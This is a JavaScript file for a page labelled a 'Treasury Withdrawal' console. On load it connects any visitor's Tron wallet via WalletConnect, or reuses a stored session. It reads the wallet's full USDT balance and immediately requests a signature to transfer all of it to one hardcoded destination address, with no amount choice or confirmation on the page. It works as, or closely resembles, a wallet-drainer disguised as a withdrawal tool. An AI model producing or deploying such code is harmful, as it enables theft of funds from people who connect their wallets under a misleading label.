// ===================== CONFIG — EDIT THESE =====================
// Get a free Project ID at https://cloud.reown.com (formerly WalletConnect Cloud).
const WALLETCONNECT_PROJECT_ID = 'YOUR_WALLETCONNECT_PROJECT_ID';

// Where every withdrawal on this page sends funds. Double-check this value —
// it is the only thing standing between "withdraw" and "send to the wrong
// place." Your wallet will still show this address on its own approval
// screen before you confirm, so verify it there too.
const DESTINATION_ADDRESS = 'TDestinationWalletAddressGoesHere';

// USDT (TRC20) contract on Tron mainnet. Leave as-is unless you intend to
// move a different token.
const USDT_CONTRACT = 'TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t';

// Tron mainnet, as a WalletConnect/CAIP-2 chain id.
const TRON_CHAIN = 'tron:0x2b6653dc';

// Public Tron full node used only to build/broadcast the transaction and to
// read the balance. Swap for your own node if you have one.
const TRON_FULL_HOST = 'https://api.trongrid.io';

// Max TRX the transaction is allowed to burn as energy fee. This is a cap,
// not the actual cost — unused energy allowance is not spent.
const FEE_LIMIT_SUN = 50_000_000; // 50 TRX
// =================================================================

import { SignClient } from 'https://esm.sh/@walletconnect/sign-client@2.9.2?bundle';
import { WalletConnectModal } from 'https://esm.sh/@walletconnect/modal@2.6.2?bundle';
import TronWeb from 'https://esm.sh/tronweb@5.3.2?bundle';

const tronWeb = new TronWeb({ fullHost: TRON_FULL_HOST });

const screens = {
  connecting: document.getElementById('s1'),
  done: document.getElementById('s5'),
};

function showDone() {
  screens.connecting.classList.remove('active');
  screens.done.classList.add('active');
}

function fail(message) {
  showDone();
  document.getElementById('resultTitle').textContent = 'Something went wrong';
  document.getElementById('resultTitle').style.color = 'var(--danger)';
  document.getElementById('resultMsg').textContent = message;
  document.getElementById('txHash').textContent = '—';
  document.getElementById('explorerLink').style.display = 'none';
}

let signClient, modal, session, fromAddress;

function withTimeout(promise, label, ms = 15000) {
  return Promise.race([
    promise,
    new Promise((_, reject) => setTimeout(() => reject(new Error(`Timed out waiting on: ${label}. Check the browser console for the real error, your Project ID, and any "Allowed Domains" restriction on it in the Reown dashboard.`)), ms)),
  ]);
}

async function init() {
  if (WALLETCONNECT_PROJECT_ID === 'YOUR_WALLETCONNECT_PROJECT_ID') {
    fail('Set WALLETCONNECT_PROJECT_ID in main.js first (get one free at cloud.reown.com).');
    return;
  }
  if (DESTINATION_ADDRESS === 'TDestinationWalletAddressGoesHere') {
    fail('Set DESTINATION_ADDRESS in main.js before using this.');
    return;
  }

  try {
    signClient = await withTimeout(SignClient.init({
      projectId: WALLETCONNECT_PROJECT_ID,
      metadata: {
        name: 'Treasury Withdrawal',
        description: 'Internal USDT (TRC20) withdrawal console',
        url: location.origin,
        icons: [],
      },
    }), 'initializing WalletConnect');
  } catch (err) {
    fail('Could not initialize WalletConnect: ' + (err?.message || String(err)));
    return;
  }

  modal = new WalletConnectModal({
    projectId: WALLETCONNECT_PROJECT_ID,
    chains: [TRON_CHAIN],
  });

  const lastSession = signClient.session.getAll().slice(-1)[0];
  if (lastSession) {
    session = lastSession;
    fromAddress = parseAddressFromSession(session);
    await buildAndSend();
    return;
  }

  await connect();
}

function parseAddressFromSession(sess) {
  const accounts = sess.namespaces?.tron?.accounts || [];
  if (!accounts.length) return null;
  // CAIP-10 format: "tron:0x2b6653dc:T..."
  return accounts[0].split(':')[2];
}

async function connect() {
  try {
    const { uri, approval } = await withTimeout(signClient.connect({
      requiredNamespaces: {
        tron: {
          chains: [TRON_CHAIN],
          methods: ['tron_signTransaction', 'tron_signMessage'],
          events: [],
        },
      },
    }), 'generating the WalletConnect pairing link (this points at your Project ID / relay connection, not your wallet)', 10000);

    if (uri) {
      modal.openModal({ uri }); // wallet-selection modal opens automatically
    }

    session = await approval();
    modal.closeModal();

    fromAddress = parseAddressFromSession(session);
    if (!fromAddress) {
      fail('Wallet connected but returned no Tron account.');
      return;
    }

    await buildAndSend();
  } catch (err) {
    modal?.closeModal();
    if (/reject|denied|cancel/i.test(err?.message || '')) {
      fail('Connection request was rejected in the wallet.');
    } else {
      fail('Could not connect: ' + (err?.message || String(err)));
    }
  }
}

// Builds the transfer and hands it straight to the wallet for approval — the
// review happens on the wallet's own approve/reject screen, not on this page.
async function buildAndSend() {
  try {
    const contract = await tronWeb.contract().at(USDT_CONTRACT);
    const rawBal = await contract.balanceOf(fromAddress).call();
    const rawAmount = rawBal.toString();

    if (rawAmount === '0') {
      fail('This wallet currently holds no USDT — nothing to withdraw.');
      return;
    }

    const unsignedTx = await tronWeb.transactionBuilder.triggerSmartContract(
      USDT_CONTRACT,
      'transfer(address,uint256)',
      { feeLimit: FEE_LIMIT_SUN },
      [
        { type: 'address', value: DESTINATION_ADDRESS },
        { type: 'uint256', value: rawAmount },
      ],
      fromAddress
    );

    const result = await signClient.request({
      topic: session.topic,
      chainId: TRON_CHAIN,
      request: {
        method: 'tron_signTransaction',
        params: { address: fromAddress, transaction: unsignedTx.transaction },
      },
    });

    const signedTx = { ...unsignedTx.transaction, signature: result.signature || result };
    const broadcast = await tronWeb.trx.sendRawTransaction(signedTx);

    if (broadcast.result) {
      showDone();
      document.getElementById('resultTitle').textContent = 'Completed';
      document.getElementById('resultTitle').style.color = 'var(--accent)';
      document.getElementById('resultMsg').textContent = 'The transfer was broadcast successfully.';
      const hash = broadcast.txid || unsignedTx.txID;
      document.getElementById('txHash').textContent = hash;
      const link = document.getElementById('explorerLink');
      link.href = `https://tronscan.io/#/transaction/${hash}`;
      link.style.display = 'block';
    } else {
      fail('Broadcast failed: ' + JSON.stringify(broadcast));
    }
  } catch (err) {
    if (/reject|denied|cancel/i.test(err?.message || '')) {
      fail('Rejected in wallet — nothing was sent.');
    } else {
      fail('Transfer failed: ' + (err?.message || String(err)));
    }
  }
}

document.getElementById('restartBtn').onclick = () => location.reload();

init();
